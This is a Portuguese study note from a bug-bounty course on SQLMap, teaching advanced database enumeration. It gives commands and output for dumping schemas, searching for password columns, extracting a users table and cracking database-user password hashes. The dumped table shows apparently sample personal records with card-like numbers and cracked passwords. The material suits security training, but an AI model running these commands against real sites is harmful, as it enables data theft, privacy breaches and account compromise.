---
tipo: curso
notion_id: 1c3b843c69aa81e3aef8c2d9a0ec6d22
fonte_url: https://app.notion.com/p/1c3b843c69aa81e3aef8c2d9a0ec6d22
titulo_original: Advanced Database Enumeration
caminho_original:
- GDS Defence
- Conteúdo
- Cursos
- Cursos
- Bug Bounty Course
- Bug Bounty Hunter Courses Notes
- SQLMap Essentials
- SQLMap Notes
tags_originais:
- Database Enumeration
ultima_edicao_origem: '2025-03-27T17:41:19.189Z'
tags:
- area/red-team-e-avaliacao-de-seguranca
- tipo/curso
- origem/gds-defence
- estudo/aula
- tema/seguranca-web
estado_importacao: completa
fonte_exportacao: 99 - Anexos/GDS Defence/Conteúdo/Cursos/Cursos/Bug Bounty Course/Bug Bounty Hunter Courses Notes/SQLMap Essentials/SQLMap Notes/Advanced Database Enumeration 1c3b843c69aa81e3aef8c2d9a0ec6d22.md
cobertura_conteudo: completa
responsavel: gds_area_14
revisao_tecnica: pendente
estado_pendencia: em_revisao
pendencias:
- Revisar precisão técnica, atualização e correspondência com a fonte antes do fechamento.
papel_estudo: aula
curso: Bug Bounty Course
modulo: SQLMap Essentials
---
# Advanced Database Enumeration

[[14 - Red Team e avaliação de segurança/Cursos/Bug Bounty Course/00 - Curso - Bug Bounty Course#SQLMap Essentials|Bug Bounty Course]]

Tags: Database Enumeration
Página: 8

### Enumeração Avançada de Dados com SQLMap

Agora que abordamos o básico da enumeração de banco de dados com o SQLMap, vamos explorar técnicas mais avançadas para enumerar dados de interesse.

### Enumeração do Esquema do Banco de Dados

Se desejamos recuperar a estrutura de todas as tabelas para obter uma visão completa da arquitetura do banco de dados, podemos usar o parâmetro `--schema`:

```bash
Gabriel D@htb[/htb]$ sqlmap -u "http://www.example.com/?id=1" --schema
```

```
...SNIP...
Database: master
Table: log
[3 columns]
+--------+--------------+
| Column | Type         |
+--------+--------------+
| date   | datetime     |
| agent  | varchar(512) |
| id     | int(11)      |
+--------+--------------+

Database: owasp10
Table: accounts
[4 columns]
+-------------+---------+
| Column      | Type    |
+-------------+---------+
| cid         | int(11) |
| mysignature | text    |
| password    | text    |
| username    | text    |
+-------------+---------+
...
Database: testdb
Table: data
[2 columns]
+---------+---------+
| Column  | Type    |
+---------+---------+
| content | blob    |
| id      | int(11) |
+---------+---------+

Database: testdb
Table: users
[3 columns]
+---------+---------------+
| Column  | Type          |
+---------+---------------+
| id      | int(11)       |
| name    | varchar(500)  |
| surname | varchar(1000) |
+---------+---------------+
```

Neste exemplo, a saída fornece a estrutura detalhada de cada tabela no banco de dados, incluindo o nome e o tipo de cada coluna.

### Busca por Dados

Quando lidamos com estruturas de banco de dados complexas, com muitas tabelas e colunas, podemos buscar por bancos de dados, tabelas e colunas de interesse usando a opção `--search`. Essa opção permite pesquisar nomes de identificadores usando o operador LIKE. Por exemplo, se estamos procurando todos os nomes de tabelas que contenham a palavra-chave "user", podemos executar o SQLMap da seguinte forma:

```bash
Gabriel D@htb[/htb]$ sqlmap -u "http://www.example.com/?id=1" --search -T user
```

```
...SNIP...
[14:24:19] [INFO] searching tables LIKE 'user'
Database: testdb
[1 table]
+-----------------+
| users           |
+-----------------+

Database: master
[1 table]
+-----------------+
| users           |
+-----------------+

Database: information_schema
[1 table]
+-----------------+
| USER_PRIVILEGES |
+-----------------+

Database: mysql
[1 table]
+-----------------+
| user            |
+-----------------+

do you want to dump found table(s) entries? [Y/n]
...SNIP...
```

Neste exemplo, podemos identificar algumas tabelas interessantes para recuperação de dados com base nos resultados da pesquisa. Também podemos tentar buscar por todos os nomes de colunas com base em uma palavra-chave específica (por exemplo, "pass"):

```bash
Gabriel D@htb[/htb]$ sqlmap -u "http://www.example.com/?id=1" --search -C pass
```

```
...SNIP...
columns LIKE 'pass' were found in the following databases:
Database: owasp10
Table: accounts
[1 column]
+----------+------+
| Column   | Type |
+----------+------+
| password | text |
+----------+------+

Database: master
Table: users
[1 column]
+----------+--------------+
| Column   | Type         |
+----------+--------------+
| password | varchar(512) |
+----------+--------------+

Database: mysql
Table: user
[1 column]
+----------+----------+
| Column   | Type     |
+----------+----------+
| Password | char(41) |
+----------+----------+

Database: mysql
Table: servers
[1 column]
+----------+----------+
| Column   | Type     |
+----------+----------+
| Password | char(64) |
+----------+----------+
```

### Enumeração e Quebra de Senhas

Depois de identificar uma tabela contendo senhas (por exemplo, `master.users`), podemos recuperar essa tabela usando a opção `-T`, como mostrado anteriormente:

```bash
Gabriel D@htb[/htb]$ sqlmap -u "http://www.example.com/?id=1" --dump -D master -T users
```

```
...SNIP...
[14:31:41] [INFO] fetching columns for table 'users' in database 'master'
[14:31:41] [INFO] fetching entries for table 'users' in database 'master'
[14:31:41] [INFO] recognized possible password hashes in column 'password'
do you want to store hashes to a temporary file for eventual further processing with other tools [y/N] N

do you want to crack them via a dictionary-based attack? [Y/n/q] Y

[14:31:41] [INFO] using hash method 'sha1_generic_passwd'
what dictionary do you want to use?
[1] default dictionary file '/usr/local/share/sqlmap/data/txt/wordlist.tx_' (press Enter)
[2] custom dictionary file
[3] file with list of dictionary files
> 1
[14:31:41] [INFO] using default dictionary
do you want to use common password suffixes? (slow!) [y/N] N

[14:31:41] [INFO] starting dictionary-based cracking (sha1_generic_passwd)
[14:31:41] [INFO] starting 8 processes
[14:31:41] [INFO] cracked password '05adrian' for hash '70f361f8a1c9035a1d972a209ec5e8b726d1055e'
[14:31:41] [INFO] cracked password '1201Hunt' for hash 'df692aa944eb45737f0b3b3ef906f8372a3834e9'
...SNIP...
[14:31:47] [INFO] cracked password 'Zc1uowqg6' for hash '0ff476c2676a2e5f172fe568110552f2e910c917'
Database: master
Table: users
[32 entries]
+----+------------------+-------------------+-----------------------------+--------------+------------------------+-------------------+-------------------------------------------------------------+---------------------------------------------------+
| id | cc               | name              | email                       | phone        | address                | birthday          | password                                                    | occupation                                        |
+----+------------------+-------------------+-----------------------------+--------------+------------------------+-------------------+-------------------------------------------------------------+---------------------------------------------------+
| 1  | 5387278172507117 | Maynard Rice      | MaynardMRice@yahoo.com      | 281-559-0172 | 1698 Bird Spring Lane  | March 1 1958      | 9a0f092c8d52eaf3ea423cef8485702ba2b3deb9 (3052)             | Linemen                                           |
| 2  | 4539475107874477 | Julio Thomas      | JulioWThomas@gmail.com      | 973-426-5961 | 1207 Granville Lane    | February 14 1972  | 10945aa229a6d569f226976b22ea0e900a1fc219 (taqris)           | Agricultural product sorter                       |
| 3  | 4716522746974567 | Kenneth Maloney   | KennethTMaloney@gmail.com   | 954-617-0424 | 2811 Kenwood Place     | May 14 1989       | a5e68cd37ce8ec021d5ccb9392f4980b3c8b3295 (hibiskus)         | General and operations manager                    |
| 4  | 4929811432072262 | Gregory Stumbaugh | GregoryBStumbaugh@yahoo.com | 410-680-5653 | 1641 Marshall Street   | May 7 1936        | b7fbde78b81f7ad0b8ce0cc16b47072a6ea5f08e (spiderpig8574376) | Foreign language interpreter                      |
| 5  | 4539646911423277 | Bobby Granger     | BobbyJGranger@gmail.com     | 212-696-1812 | 4510 Shinn Street      | December 22 1939  | aed6d83bab8d9234a97f18432cd9a85341527297 (1955chev)         | Medical records and health information technician |
| 6  | 5143241665092174 | Kimberly Wright   | KimberlyMWright@gmail.com   | 440-232-3739 | 3136 Ralph Drive       | June 18 1972      | d642ff0feca378666a8727947482f1a4702deba0 (Enizoom1609)      | Electrologist                                     |
| 7  | 5503989023993848 | Dean Harper       | DeanLHarper@yahoo.com       | 440-847-8376 | 3766 Flynn Street      | February 3 1974   | 2b89b43b038182f67a8b960611d73e839002fbd9 (raided)           | Store detective                                   |
| 8  | 4556586478396094 | Gabriela Waite    | GabrielaRWaite@msn.com      | 732-638-1529 | 2459 Webster Street    | December 24 1965  | f5eb0fbdd88524f45c7c67d240a191163a27184b (ssival47)         | Telephone station installer                       |
```

Como mostrado no exemplo acima, o SQLMap possui capacidades automáticas de quebra de hashes de senhas. Após recuperar qualquer valor que se assemelhe a um formato de hash conhecido, o SQLMap solicita a realização de um ataque baseado em dicionário nos hashes encontrados.

Ataques de quebra de hash são realizados de forma multiprocessada, com base no número de núcleos disponíveis no computador do usuário. Atualmente, há suporte para a quebra de 31 tipos diferentes de algoritmos de hash, com um dicionário incluído contendo 1,4 milhões de entradas (compilado ao longo dos anos com as entradas mais comuns aparecendo em vazamentos de senhas publicamente disponíveis). Portanto, se uma senha hash não for escolhida aleatoriamente, há uma boa probabilidade de que o SQLMap a quebre automaticamente.

### Enumeração e Quebra de Senhas de Usuários do DB

Além das credenciais de usuários encontradas em tabelas de banco de dados, também podemos tentar despejar o conteúdo de tabelas de sistema que contêm credenciais específicas do banco de dados (por exemplo, credenciais de conexão). Para facilitar todo o processo, o SQLMap possui um parâmetro especial `--passwords`, projetado especialmente para essa tarefa:

```bash
Gabriel D@htb[/htb]$ sqlmap -u "http://www.example.com/?id=1" --passwords --batch
```

```
plaintextCopy code
...SNIP...
[14:25:20] [INFO] fetching database users password hashes
[14:25:20] [WARNING] something went wrong with full UNION technique (could be because of limitation on retrieved number of entries). Falling back to partial UNION technique
[14:25:20] [INFO] retrieved: 'root'
[14:25:20] [INFO] retrieved: 'root'
[14:25:20] [INFO] retrieved: 'root'
[14:25:20] [INFO] retrieved: 'debian-sys-maint'
do you want to store hashes to a temporary file for eventual further processing with other tools [y/N] N

do you want to perform a dictionary-based attack against retrieved password hashes? [Y/n/q] Y

[14:25:20] [INFO] using hash method 'mysql_passwd'
what dictionary do you want to use?
[1] default dictionary file '/usr/local/share/sqlmap/data/txt/wordlist.tx_' (press Enter)
[2] custom dictionary file
[3] file with list of dictionary files
> 1
[14:25:20] [INFO] using default dictionary
do you want to use common password suffixes? (slow!) [y/N] N

[14:25:20] [INFO] starting dictionary-based cracking (mysql_passwd)
[14:25:20] [INFO] starting 8 processes
[14:25:26] [INFO] cracked password 'testpass' for user 'root'
database management system users password hashes:

[*] debian-sys-maint [1]:
    password hash: *6B2C58EABD91C1776DA223B088B601604F898847
[*] root [1]:
    password hash: *00E247AC5F9AF26AE0194B41E1E769DEE1429A29
    clear-text password: testpass

[14:25:28] [INFO] fetched data logged to text files under '/home/user/.local/share/sqlmap/output/www.example.com'

[*] ending @ 14:25:28 /2020-09-18/
```

Dica: O parâmetro `--all` em combinação com o parâmetro `--batch`, realizará automaticamente todo o processo de enumeração no alvo e fornecerá todos os detalhes de enumeração. Isso significa que tudo que for acessível será recuperado, potencialmente levando um longo tempo para a conclusão. Precisaremos encontrar os dados de interesse nos arquivos de saída manualmente.
